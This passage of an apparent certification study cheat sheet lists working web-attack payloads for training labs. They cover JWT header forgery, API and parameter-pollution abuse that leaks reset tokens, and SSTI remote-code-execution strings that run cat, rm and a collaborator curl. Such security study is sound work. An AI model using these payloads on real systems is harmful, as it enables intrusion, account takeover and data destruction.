```

- The server verifies with the public key you embedded in the `jwk` header, so a token signed with your private key validates. Change `"sub": "administrator"` first, then embed.

### Lab: JWT authentication bypass via jku header injection

**Payloads**

Host this JWK Set on the exploit server (the field must be `keys`, plural):

```json
{
    "keys": [
        {
            "kty": "RSA",
            "e": "AQAB",
            "kid": "<YOUR-GENERATED-KEY-KID>",
            "n": "<YOUR-GENERATED-KEY-MODULUS>"
        }
    ]
}
```

JWT header:

```json
{
    "kid": "<YOUR-GENERATED-KEY-KID>",
    "jku": "https://exploit-YOUR-ID.exploit-server.net/",
    "alg": "RS256"
}
```

- Set `"sub": "administrator"` in the payload and **sign with your private key**. The server fetches your JWK Set, matches the `kid`, and verifies with your public key.

### Lab: JWT authentication bypass via kid header path traversal

**Payloads**

```text
kid: ../../../../../../dev/null
```

JWT Editor → Keys → New Symmetric Key → Generate → set `k` to:

```text
AA==
```

- The server loads the key from `/opt/keys/{kid}` → traversal lands on `/dev/null` (empty file). `AA==` is the base64 encoding of an empty key (`echo -n "\0" | base64`). Set `"sub": "administrator"` and sign with that key.
- Real-world chain: the [Streamcore](/posts/yeswehackstreamcore/) dojo points `kid` at a known-content file (`../README`) to forge an admin token.

### Exam notes (repos)

- DingyShark: weak keys are flagged by Burp's **passive scanner** — don't skip it.
- All six attacks end the same way: `"sub": "administrator"` → `/admin` → `/admin/delete?username=carlos`.

## Prototype Pollution {#prototype-pollution}

> **TODO** - add Prototype Pollution payloads.

## GraphQL API Vulnerabilities {#graphql-api-vulnerabilities}

> **TODO** - add GraphQL API Vulnerabilities payloads.

## Race Conditions {#race-conditions}

> **TODO** - add Race Conditions payloads.

## NoSQL Injection {#nosql-injection}

> **TODO** - add NoSQL Injection payloads.

## API Testing {#api-testing}

Payloads and workflows from the verified write-up ([API Testing](/posts/api/)). The labs revolve around the `/api` endpoint family: enumerate with `OPTIONS`, read the API docs page, and abuse JSON bodies. Always inspect JS bundles (`static.js`, `main.*.js`) — they leak routes and parameter names.

### Lab: Exploiting an API endpoint using documentation

**Payloads**

```http
DELETE /api/users/carlos HTTP/1.1
```

- The site exposes an API-usage page (linked from `/api`). It documents `DELETE /users/{username}` — call it directly and carlos is gone.

### Lab: Exploiting an unused API endpoint

**Payloads**

```http
PATCH /api/products/1/price HTTP/1.1
Content-Type: application/json

{"price": 0}
```

- Crawl with FoxyProxy to find `/api/products/1/price`; `OPTIONS` shows only `GET` and `PATCH` are allowed. The endpoint needs `Content-Type: application/json` — send the JSON body and buy the jacket for $0.00.

### Lab: Exploiting a mass assignment vulnerability

**Payloads**

```http
POST /api/checkout HTTP/1.1
Content-Type: application/json

{
    "chosen_discount": {
        "percentage": 100
    },
    "chosen_products": [
        {
            "product_id": "1",
            "quantity": 1
        }
    ]
}
```

- `POST /api/checkout` accepts client-controlled fields. Setting `percentage: 100` applies a 100% discount; dropping `item_price` lets the server price it.

### Lab: Exploiting server-side parameter pollution in a query string

**Payloads**

Chain hidden server-side parameters into `username` — `%26` (`&`) appends a second parameter, `%23` (`#`) comments out the rest:

```text
csrf=<CSRF>&username=administrator%26reset_toke=123     → "Parameter is not supported." (dead parameter)
csrf=<CSRF>&username=administrator%23reset_toke=123     → "Field not specified." (a `field` parameter exists!)
csrf=<CSRF>&username=administrator%26field=123          → "Invalid field." (confirmed — wrong value)
```

Enumerate `field` values with Intruder → payload type **Server-side variable name payload** (Burp Pro). `username` and `email` exist:

```text
csrf=<CSRF>&username=administrator%26field=email%23          → {"type":"email","result":"*****@normal-user.net"}
csrf=<CSRF>&username=administrator%26field=reset_token%23    → leaks the admin's reset token
```

Then open `/forgot-password?reset_token=<TOKEN>` → set a new password → log in as administrator → delete carlos. Fuzz wordlist: `/usr/share/wordlists/seclists/Discovery/Web-Content/burp-parameter-names.txt`.

### Lab: Exploiting server-side parameter pollution in a REST URL

**Payloads**

The `username` value is embedded in a server-side request path — traverse out of it:

```text
username=../../../../%23               → "Invalid route" (input lands in a path)
username=../../../../openapi.json%23   → dumps the API definition
```

The openapi spec reveals the internal route `/api/internal/v1/users/{username}/field/{field}`. Reach it through the same injection:

```text
username=../../v1/users/administrator/field/passwordResetToken%23
```

The response leaks the admin's `passwordResetToken` → use it at `/forgot-password?passwordResetToken=<TOKEN>` → reset the password → log in as admin → delete carlos.

### Exam tips (from the write-up + repos)

- `OPTIONS` on any `/api/*` endpoint lists allowed methods — cheap way to find `PATCH`/`POST`/`DELETE` surfaces.
- `#` comments out the rest of the server-side path; `&` appends a second parameter. Errors ("Parameter is not supported" vs "Field not specified" vs "Invalid field") are your oracle for mapping hidden params.
- py-us3r lists these two labs (mass assignment + query-string pollution) as exam-stage-2 material.

## Web Cache Deception {#web-cache-deception}

> **TODO** - add Web Cache Deception payloads.

## Essential Skills {#essential-skills}

> **TODO** - add Essential Skills payloads.

## Server-Side Template Injection (SSTI) {#ssti}

Payloads from the verified write-up ([SSTI](/posts/ssti/)) plus the engine payload lists from the BSCP study repos (botesjuan `ssti.md`, DingyShark). SSTI is a direct road to RCE and a stage-3 favorite (`/home/carlos/secret`). Identify the engine first, then pick the payload family.

### Identification probes

Send the HackTricks polyglot first: {{< ssti-polyglot >}} — it combines the special characters of almost every template engine in one string, so if the input is parsed as a template it throws an error, and a verbose error often names the engine directly.

```text
{{7*7}}               (Jinja2/Twig/Handlebars → 49; {{7*'7'}} → 7777777 = Jinja2, 49 = Twig)
${7*7}                (FreeMarker/Mako → 49; a{*comment*}b renders "ab" = Smarty)
<%= 7*7 %>            (ERB/Ruby → 49)
#{7*7}                (Ruby/ERB alternative)
${{7*7}}              (Tornado/Blade style)
```

- Verbose errors are gold: request a nonexistent attribute (`user.doesnotexist`, `${ doesnotexist }`) and read the stack trace — Jinja2, Tornado, FreeMarker and Handlebars all leak their names. The [SSTImap](https://github.com/vladko312/SSTImap) tool automates detection. DingyShark's tip: the reflection point is often "View details → Unfortunately this product is out of stock" (`message` param) or an admin "Edit template" panel.

### Lab: Basic server-side template injection (ERB)

**Payloads**

```text
<%= Dir.entries('/') %>
```

URL-encoded for GET:

```text
?message=<%25%3d+Dir.entries('/')+%25>
```

Delete the target file:

```text
<% File.delete('/home/carlos/morale.txt') %>
```

- `<%= %>` evaluates and prints; `<% %>` executes silently. Ruby's `Dir`/`File` classes are directly reachable.

**Exam payload (botesjuan — read the secret instead):**

```text
<%= system("cat /home/carlos/secret") %>
<%25+system("cat+/home/carlos/secret")+%25>
```

### Lab: Basic server-side template injection (code context, Tornado)

**Payloads**

The input lands **inside** an already-open `{{ ... }}` expression, so close it first:

```text
user.name}}{% import os %}{{ os.popen("whoami").read() }}
```

- `user.name` keeps the original expression valid, `}}` closes the app's bracket, then `{% import os %}` + `os.popen` gives RCE. For file deletion: `os.popen("rm /home/carlos/morale.txt").read()`.

**Repo variant (DingyShark):**

```text
blog-post-author-display=user.first_name}}{%+import+os+%}{{os.system('rm+morale.txt')}}
```

### Lab: Server-side template injection using documentation (FreeMarker)

**Payloads**

```text
${"freemarker.template.utility.Execute"?new()("id")}
```

- `?new()` instantiates the Java class by name; `freemarker.template.utility.Execute` runs OS commands. Confirm with `id`, list with `ls /home/carlos`, delete with `rm /home/carlos/morale.txt`.

**Repo variant (botesjuan):**

```text
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("cat /home/carlos/secret") }
```

### Lab: Server-side template injection in an unknown language (Handlebars)

**Payloads**

Fuzz with the probe list, catch the 500 parse error (names `handlebars`), then deliver the block-parameter payload:

```text
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return require('child_process').exec('rm /home/carlos/morale.txt');"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}
            {{this}}
          {{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

- Handlebars is logic-less, but `string.sub.constructor` reaches the `Function` constructor → `require('child_process').exec(...)` = RCE. Blind confirmation: `exec('curl http://YOUR-COLLABORATOR.oastify.com')` then Poll now.

### Lab: Server-side template injection with information disclosure (Django DTL)

**Payloads**

```text
{% debug %}
```

```text
{{ settings.SECRET_KEY }}
```

- DTL forbids arbitrary expressions, but `{% debug %}` dumps the whole context. `{{ settings.ADMINS }}` returns `[]` (default) — proving `settings` is reachable — then read `SECRET_KEY` and submit it.

### Lab: Server-side template injection in a sandboxed environment (FreeMarker)

**Payloads**

```text
<#assign classloader=product.class.protectionDomain.classLoader>
<#assign owc=classloader.loadClass("freemarker.template.ObjectWrapper")>
<#assign dwf=owc.getField("DEFAULT_WRAPPER").get(null)>
<#assign ec=classloader.loadClass("freemarker.template.utility.Execute")>
${dwf.newInstance(ec,null)("id")}
```

- The sandbox blocks `?new()` but not the reflection walk: `product.class` → `protectionDomain` → `classLoader` → load `Execute` yourself → instantiate via `DEFAULT_WRAPPER` → run. Swap `id` for `ls` / `cat /home/carlos/my_password.txt`.

### Exam variant: admin panel password-reset email SSTI (DingyShark/py-us3r)

**Payloads**

The admin panel's password-reset email template is Jinja2 — inject through the new-email field:

```text
newEmail={{username}}!{{+self.init.globals.builtins.import('os').popen('cat+/home/carlos/secret').read()+}}
&csrf=<CSRF>
```

- Then click "Reset password" — the rendered email (or the response) contains the secret. `self.init.globals.builtins` is the sandbox-less ladder from `self` to `__import__('os')`.